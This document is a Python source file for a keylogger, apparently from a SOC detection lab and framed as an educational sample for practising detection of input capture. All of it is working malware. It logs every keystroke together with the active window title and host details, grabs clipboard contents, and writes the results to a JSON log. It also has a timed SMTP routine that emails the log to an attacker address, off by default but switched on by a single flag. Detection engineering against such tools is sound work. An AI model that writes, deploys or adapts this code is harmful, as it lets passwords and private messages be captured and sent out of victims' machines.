"""
Keylogger - Educational Malware Sample
=======================================
Purpose: Simulate endpoint threat for SOC detection engineering practice.
Author:  Mahmoud (SOC Detection Lab)
MITRE:   T1056.001 - Input Capture: Keylogging

WARNING: For educational and authorized testing only.
         Running this on systems without explicit permission is illegal.
"""

import os
import json
import time
import socket
import smtplib
import threading
import platform
from datetime import datetime
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

try:
    from pynput import keyboard
    import pyperclip
except ImportError:
    print("[!] Missing dependencies. Run: pip install pynput pyperclip")
    exit(1)

# ─── Configuration ────────────────────────────────────────────────────────────
LOG_FILE       = "keylog.json"
EMAIL_ENABLED  = False          # Set True and fill creds to enable exfil simulation
EMAIL_INTERVAL = 300            # seconds between email reports
SMTP_HOST      = "smtp.gmail.com"
SMTP_PORT      = 587
SMTP_USER      = "attacker@example.com"
SMTP_PASS      = "password"
SMTP_TO        = "attacker@example.com"
# ──────────────────────────────────────────────────────────────────────────────

session_buffer = []
session_start  = datetime.utcnow().isoformat()
hostname       = socket.gethostname()
os_info        = platform.system() + " " + platform.release()
lock           = threading.Lock()


def get_active_window() -> str:
    """Return the title of the currently focused window (best-effort)."""
    try:
        if platform.system() == "Windows":
            import ctypes
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
            buf = ctypes.create_unicode_buffer(length + 1)
            ctypes.windll.user32.GetWindowTextW(hwnd, buf, length + 1)
            return buf.value or "Unknown"
        elif platform.system() == "Darwin":
            from AppKit import NSWorkspace
            return NSWorkspace.sharedWorkspace().activeApplication()["NSApplicationName"]
        else:
            # Linux – requires xdotool
            import subprocess
            result = subprocess.run(
                ["xdotool", "getactivewindow", "getwindowname"],
                capture_output=True, text=True, timeout=1
            )
            return result.stdout.strip() or "Unknown"
    except Exception:
        return "Unknown"


def build_entry(key_value: str) -> dict:
    return {
        "timestamp": datetime.utcnow().isoformat() + "Z",
        "host":      hostname,
        "os":        os_info,
        "window":    get_active_window(),
        "key":       key_value,
    }


def flush_to_disk():
    """Append buffered entries to the JSON-lines log file."""
    with lock:
        if not session_buffer:
            return
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            for entry in session_buffer:
                f.write(json.dumps(entry) + "\n")
        session_buffer.clear()


def send_email_report():
    """Exfiltrate log via SMTP (simulation). Runs on a background timer."""
    if not EMAIL_ENABLED:
        return
    try:
        flush_to_disk()
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            body = f.read()

        msg = MIMEMultipart()
        msg["From"]    = SMTP_USER
        msg["To"]      = SMTP_TO
        msg["Subject"] = f"[Keylog] {hostname} – {datetime.utcnow().strftime('%Y-%m-%d %H:%M')} UTC"
        msg.attach(MIMEText(body, "plain"))

        with smtplib.SMTP(SMTP_HOST, SMTP_PORT) as server:
            server.starttls()
            server.login(SMTP_USER, SMTP_PASS)
            server.sendmail(SMTP_USER, SMTP_TO, msg.as_string())

        print(f"[*] Report emailed at {datetime.utcnow().isoformat()}")
    except Exception as e:
        print(f"[!] Email failed: {e}")
    finally:
        # Schedule next report
        threading.Timer(EMAIL_INTERVAL, send_email_report).start()


def capture_clipboard():
    """Log current clipboard contents (one-shot sample)."""
    try:
        clip = pyperclip.paste()
        if clip:
            entry = build_entry(f"[CLIPBOARD: {clip[:200]}]")
            with lock:
                session_buffer.append(entry)
    except Exception:
        pass


# ─── Keyboard Listener Callbacks ──────────────────────────────────────────────
_current_keys = []

def on_press(key):
    try:
        k = key.char  # printable character
    except AttributeError:
        k = f"[{key.name.upper()}]"  # special key, e.g. [ENTER], [BACKSPACE]

    entry = build_entry(k)
    with lock:
        session_buffer.append(entry)

    # Flush every 50 keystrokes
    if len(session_buffer) >= 50:
        flush_to_disk()


def on_release(key):
    # Stop listener on ESC (useful during testing)
    if key == keyboard.Key.esc:
        flush_to_disk()
        return False


# ─── Entry Point ──────────────────────────────────────────────────────────────
if __name__ == "__main__":
    print(f"[*] Keylogger started on {hostname} ({os_info})")
    print(f"[*] Logging to: {os.path.abspath(LOG_FILE)}")
    print(f"[*] Press ESC to stop.\n")

    # Snapshot clipboard at startup
    capture_clipboard()

    # Start email exfil timer if enabled
    if EMAIL_ENABLED:
        threading.Timer(EMAIL_INTERVAL, send_email_report).start()

    # Periodic disk flush every 30 s
    def _periodic_flush():
        flush_to_disk()
        threading.Timer(30, _periodic_flush).start()
    threading.Timer(30, _periodic_flush).start()

    # Start keyboard listener (blocking)
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()

    print("\n[*] Keylogger stopped. Final flush...")
    flush_to_disk()
    print(f"[*] Log saved to {LOG_FILE}")
